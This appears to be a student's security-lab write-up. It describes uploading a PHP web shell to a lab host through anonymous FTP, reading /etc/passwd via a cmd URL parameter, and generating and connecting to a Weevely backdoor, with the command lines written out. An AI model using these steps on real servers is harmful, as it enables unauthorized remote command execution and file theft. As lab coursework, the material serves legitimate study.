Deliverable #1:

![image](https://github.com/zacharylongo/Tech-Journals/assets/71234688/2ece92d6-e29a-4d12-acfe-c63950e0dfa9)


* To accomplish this I utilized "donttouchme.php"

* `ftp anonymous@10.0.5.25`

* `lcd (path that to backdoor)`

* cd upload 

You should then be able to see the file after running `ls`

By navigating to `http://10.0.5.25/upload/donttouchme.php?cmd=cat+/etc/passwd` you should get similar results:



![image](https://github.com/zacharylongo/Tech-Journals/assets/71234688/263c893b-966f-49b7-9204-fa45ac0f2853)

* Using wireshark I was able to find the tcp stream and its contents:

![image](https://github.com/zacharylongo/Tech-Journals/assets/71234688/023c0758-1de0-4a1b-b1ff-930faf37cabd)

# Deliverable 2

Using Weevely I created a PHP backdoor: `weevely generate guest om_weeve.php.

I then used the earlier method to upload the new file.

* Back on my local box I used `weevely http://10.0.5.25/upload/om_weeve.php guest` to get the desired output.

# Deliverable 3:

![image](https://github.com/zacharylongo/Tech-Journals/assets/71234688/d0e9bb80-f014-4693-8158-e8b3e3607f7b)

# Reflection

I was able to get through this lab with slight diffculty. This difficulty due to rampant syntax issues due to key replacements on my machine. (IE: arrow keys were outputting awsd respectively rather than their desired function).

Besides this, the lab went swimmingly.
